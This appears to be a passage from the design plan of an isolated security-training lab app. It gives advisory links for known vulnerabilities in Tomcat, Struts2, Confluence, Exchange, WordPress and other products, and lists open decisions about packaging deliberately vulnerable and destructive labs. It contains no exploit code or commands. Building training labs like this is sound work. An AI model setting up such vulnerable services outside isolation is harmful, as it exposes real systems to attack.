- Tomcat: <https://tomcat.apache.org/security-9.html>, <https://tomcat.apache.org/security-11.html>
- Struts2: <https://nvd.nist.gov/vuln/detail/CVE-2017-5638>
- OFBiz: <https://lists.apache.org/thread/9tmf9qyyhgh6m052rhz7lg9vxn390bdv>
- Confluence: <https://confluence.atlassian.com/security/cve-2023-22515-privilege-escalation-vulnerability-in-confluence-data-center-and-server-1295682276.html>
- GitLab: <https://docs.gitlab.com/releases/patches/patch-release-gitlab-19-3-2-released/>
- TeamCity: <https://blog.jetbrains.com/teamcity/2024/03/additional-critical-security-issues-affecting-teamcity-on-premises-cve-2024-27198-and-cve-2024-27199-update-to-2023-11-4-now/>, <https://www.cve.org/CVERecord?id=CVE-2026-136858>
- WebLogic: <https://www.oracle.com/security-alerts/cpuoct2020.html>
- ColdFusion: <https://nvd.nist.gov/vuln/detail/CVE-2023-26360>
- Exchange: <https://proxylogon.com/>, <https://www.cisa.gov/news-events/cybersecurity-advisories/aa21-062a>
- WordPress: <https://github.com/vulhub/vulhub/tree/master/wordpress/CVE-2026-63030>
- Erlang: <https://github.com/erlang/otp/security/advisories/GHSA-37cp-fgue-ghfv>
- KEV details: <https://www.cisa.gov/known-exploited-vulnerabilities-catalog>

**Project sources**

- `plan/lab.md` — lab goals, isolation model, catalog, content layout.
- `plan/destructive-mode.md` — safety modes and destructive variants.
- `research/network-isolation.md` — wiphy netns, hwsim, helper design.
- `research/cve-candidates.md` — the proof-only pack; do not mix.
- `research/whisperpair.md` — BLE protocol and simulator design.
- `AGENTS.md`, `plan/rules.md` — hard rules and the QEMU conflict.

---

## 15. Open decisions

1. **QEMU exception.** Amend AGENTS.md to allow an optional libvirt/QEMU backend, or drop the VM tier. Recommended: amend, with the backend off by default and no bundled hypervisor.
2. **Proprietary images.** Decide whether the app may point at Vulhub's WebLogic/Confluence/ColdFusion images or must require user-supplied media. Recommended: the latter for shipping; the former is acceptable for a local, non-distributed developer build.
3. **Java2Shell.** Ship the crash/corruption lab with an AVX-512 gate, or omit it until Calif publishes a product chain. Recommended: ship the trigger, label it "memory corruption, no RCE", and hide it on unsupported CPUs.
4. **PHP2Shell destructiveness.** It is the only Tier 1 lab that can OOM its container by design. Keep it Tier 1, but put it behind the destructive badge and T6.
5. **Windows ISO flow.** A URL field plus SHA-256 plus a license acknowledgement is the minimum. Do not host ISOs, do not link to third-party mirrors, and do not build a Windows VM without an explicit user action.
6. **Wi-Fi host modification.** KRACK needs `nohwcrypt` (global, reboot to restore). Either accept it only on a dedicated test host, or ship KRACK as a "bring your own second machine" lab, not an in-app lab.
7. **GitLab on 8 GB hosts.** The image needs ~6 GB. Hide it when `MemTotal < 12 GB` unless the user overrides.
8. **Lab pack size.** Tier 1 + Tier 2 images are ~5–6 GB compressed (GitLab, TeamCity and WebLogic dominate). Ship a core pack (Tier 1, ~2.3 GB) and let the user download the rest per lab.

